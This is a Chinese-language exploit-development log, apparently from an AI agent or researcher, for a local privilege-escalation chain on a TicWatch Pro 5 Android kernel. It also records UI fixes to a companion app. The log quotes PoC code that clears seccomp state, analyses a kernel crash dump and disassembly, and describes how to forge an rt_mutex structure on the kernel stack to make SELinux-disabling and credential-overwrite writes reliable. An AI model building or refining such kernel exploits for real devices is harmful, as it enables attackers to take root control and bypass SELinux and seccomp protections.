# Round 26 — 圆屏布局修复 + SELinux 判定修复 + W1 崩溃根因定位

时间：2026-09-29 13:32–13:50
设备：TicWatch Pro 5（dace/SW5100），**466×466 圆屏，density 320**，
`5.15.144-android13-8-gc8ae98590581-ab151`，user 版，32 位用户态。

---

## 1. 圆屏布局（用户反馈 #1）→ 已修

**问题**：原来只给了 `padding(8.dp)`，按钮/文字落到圆形切掉的四角里。

**几何**：233dp 直径圆的**内接正方形**边长 = 233/√2 ≈ **165dp** ⇒ 左右各留
约 34dp。但圆屏上下端的可用宽度远大于内接正方形，所以竖直方向不必留那么多。

**最终布局**（`MainActivity.kt::Screen`）：
- 左右 `26.dp`、上下 `12.dp` 内边距
- 状态行 14sp 粗体 / uid 8sp / domain 7sp（单行截断）
- 按钮 **固定 78dp × 28dp** ×3 行（不用 `weight`：Compose 里 `weight` 的
  顶层导入会撞到 internal 符号，`RowColumnParentData?.weight` 编译不过）
- 日志区 `weight(1f)`，7.5sp / 行高 9.5sp

**验证**（`work/screen2.png`）：标题、完整 domain 串
（`u:r:untrusted_app:s0:c96,c256,c512,c768` 一行放得下）、三行按钮、底部日志区
全部落在圆内。

---

## 2. `SELinux` 一直显示 unknown（用户反馈 #2）→ 已修

**原因**：`getEnforce()` 读 `/sys/fs/selinux/enforce` 失败就返回 -1，UI 映射成
`unknown (selinuxfs unreadable)`。而失败是**必然的**——sepolicy 里
untrusted_app 没有读 selinuxfs 的规则。

**关键纠正**：**这个失败本身就是答案**。
- enforcing ⇒ 拒绝生效 ⇒ `open` 返回 **EACCES**
- permissive ⇒ 同一条拒绝只被 audit ⇒ `open` **成功**

所以 `EACCES` 应当判定为 **ENFORCING(=1)**，而不是 unknown。已改
（`jni_bridge.c`），并在日志里明确写出
`selinuxfs read denied by sepolicy -> ENFORCING`。

另加 `getContext()`：读 `/proc/self/attr/current`，**任何 domain 都读得到**，
enforcing 下也能用，UI 上显示当前 SELinux 域（现在是
`u:r:untrusted_app:s0:...`）。

**验证**（`work/screen2.png`）：界面显示红色 **SELinux ENFORCING**。

---

## 3. seccomp：PoC 里其实**已有现成的 W3**

上一轮我从 `el0_svc_common` 反汇编推出"清 `thread_info.flags` 的 bit11"。
这一轮在 PoC 源码里发现**上游早就实现了**（`main.c` W3 段 + `target.h`）：

```c
#define TIF_SECCOMP_BIT 11
...
for (int attempt = 1; attempt <= 6; attempt++) {
  pr_info("W3: TIF_SECCOMP+mode attempt %d/6\n", attempt);
  do_one_write(flags_target, "W3: TIF_SECCOMP", 1, 1);   // task+0，清 bit11
  usleep(50000);
  do_one_write(mode_target,  "W3: seccomp mode", 1, 1);  // task+TASK_SECCOMP_OFF
}
```

并且注释点明了关键：**`seccomp.mode != 0` 时 `fork()` 会重新挂上 `TIF_SECCOMP`**，
所以必须把 `mode` 也清零。文件头写明整条链是
`W1: SELinux permissive -> W2: cred = init_cred -> W3: seccomp bypass`。

⇒ **不需要我自己造 W3**；只需要让 W1 落地。

---

## 4. 直接跑完整链：仍然崩，但根因收敛了

`./gl_full`（= `gl_dace44`，无参数 = 完整链）从 **adb shell** 跑，attempt 1 就 panic：

```
RC=255, 设备掉线
ro.boot.bootreason = kernel_panic,oops:_fatal_exception
```

崩溃现场（`work/pstore/dmesg-ramoops-1.full1.txt`）：

```
CPU: 2 PID: 22031 Comm: gl_full
pc : rt_mutex_adjust_prio_chain+0x4b8/0x14c0
fault: 0000007fe28b3026        ← 用户态地址
x27: ffffff8053e3ce80          ← 末位 e80 == LOCK_OFF ⇒ 正是我们的 fake_lock
```

**注意**：这次是 **adb shell** 触发的。上一轮把 App 侧的崩溃归因于"App 语境"
（内存压力/热窗口）是**不成立**的——这是**确定性**故障，与 App 无关。

### 4.1 反汇编确认 x27 的语义

```
+0x490  cmp  x27, x13           ; x27 = lock, x13 = task
+0x498  add  x8, x27, #0x18
+0x49c  ldar x8, [x8]           ; x8 = lock->owner      (rt_mutex_base.owner@0x18)
+0x4a0  and  x8, x8, #~1        ; 去掉 RT_MUTEX_OWNER_PENDING
+0x4a4  cmp  x8, x5             ; 与 top_task 比
+0x4ac  tbz  w20, #0, +0x4cc    ; w20 = 死锁检测标志
+0x4b0  ldr  x0, [x27, #0x10]   ; x0 = lock->waiters.rb_leftmost
+0x4b4  cbz  x0, +0x4c28
+0x4b8  ldr  x8, [x0, #0x38]    ; x8 = waiter->lock   ★ 崩
+0x4c0  cmp  x8, x27            ; 这个 waiter 是不是阻塞在本 lock 上
```

### 4.2 结论：**写入侧对了，读侧落空**

- `x27` 的值与 stamp 进 `waiter+0x38` 的 `fake_lock` **完全一致** ⇒
  组播盖章（`setsockopt` 拷贝到内核栈 `greqs`，覆盖 `waiter+0x38`）**是成功的**，
  `off = 0x60` 正确。
- 但 `*(fake_lock + 0x10)` 读回来**不是**我们写进 skb 页的 `fake_w0`
  （`payload_base + W0_OFF`，一个内核地址），而是一个用户态地址。
- ⇒ **喷出来的那一页并没有落在 `payload_base`**。写侧（内核栈上的 stamp）
  可靠，读侧（skb frag 页）落空。

这与之前"用 `--w1-only` 有时成功"并不矛盾：成功轮只是那一次 reclaim 恰好落对。

### 4.3 下一步的修复思路（**不需要再崩设备**）

既然 `off = 0x60` 已知、且拷贝缓冲区就是内核栈上那 264 字节，**可以干脆不要
skb 页**：把 `fake_lock` 指到**被拷贝的那段缓冲区里**——

```
greqs        = waiter - 0x60          （已知）
fake_lock    = waiter - 0x60          ⇒ 落在拷贝缓冲区的 offset 0
lock->wait_lock      @ fake_lock+0x00 = 缓冲区 offset 0x00
lock->waiters.rb_root@ fake_lock+0x08 = 缓冲区 offset 0x08
lock->waiters.rb_leftmost @ +0x10     = 缓冲区 offset 0x10   ★ 本次读空的字段
lock->owner          @ fake_lock+0x18 = 缓冲区 offset 0x18
```

缓冲区覆盖 `[waiter-0x60, waiter-0x60+0x108)`，而 waiter 自身字段在
`waiter+0x00 .. waiter+0x50`（缓冲区 offset `0x60..0xb0`）——**两者不重叠**，
所以可以在缓冲区里完整摆一个 `rt_mutex_base`，全部字段都"现在就在内核栈上"，
彻底绕开 reclaim 落点问题。

---

## 5. 本轮产出

| 文件 | 说明 |
|---|---|
| `work/GhostLockApp/.../MainActivity.kt` | 圆屏布局 + domain 显示 |
| `work/GhostLockApp/.../jni_bridge.c` | `getEnforce` EACCES⇒ENFORCING；新增 `getContext` |
| `work/GhostLockApp/.../NativeBridge.kt` | 同步注释与声明 |
| `work/GhostLockApp/.../AppZygote.kt` | app zygote 提权实测（记录结论） |
| `work/GhostLockApp/libmagica/.../magica.cpp` | uid/gid 阶梯 + **凭证校验**（`SECCOMP_RET_TRAP` 会伪造成功） |
| `work/screen2.png` | 圆屏布局验证截图 |
| `work/magica_test5.log` | app zygote（2 层 filter）也被拦的证据 |
| `work/pstore/dmesg-ramoops-1.full1.txt` | adb 全链崩溃转储 |

### Magica 现状（结论未变，证据补齐）

| 上下文 | Seccomp filters | CapEff | 改 uid 的 syscall |
|---|---|---|---|
| 普通 App 进程 | 1 | 0 | 放行（EPERM） |
| app zygote | 2 | **0x1c0** | **全部 SIGSYS** |
| 隔离服务 | 3 | **0x1c0** | **全部 SIGSYS** |

⇒ **"有 capability 的进程一定 ≥2 层 filter，改 uid 必被拦；filter 少的进程没有
capability"**。Magica 本身**无法在本设备自举**，必须先把 seccomp 关掉（靠 W1+W3
或 root 后 `stop/start`）。`adb shell stop` / `start` 实测返回 **"Must be root"**。
